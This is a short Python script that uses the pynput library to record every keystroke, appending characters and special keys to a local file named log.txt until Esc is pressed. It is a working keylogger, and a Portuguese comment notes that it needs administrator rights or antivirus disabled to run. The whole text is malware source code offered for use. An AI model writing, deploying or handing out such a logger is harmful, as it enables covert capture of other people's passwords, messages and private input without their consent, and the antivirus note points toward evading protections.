from pynput import keyboard

log_file = "log.txt"

def on_press(key):
    with open(log_file, "a") as f:
        try:
            f.write(f'{key.char}')
        except AttributeError:
            f.write(f' [{key}] ')

def on_release(key):
    if key == keyboard.Key.esc:
        return False

# Nota: Este script requer permissões de administrador ou desativação do AV para rodar localmente
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
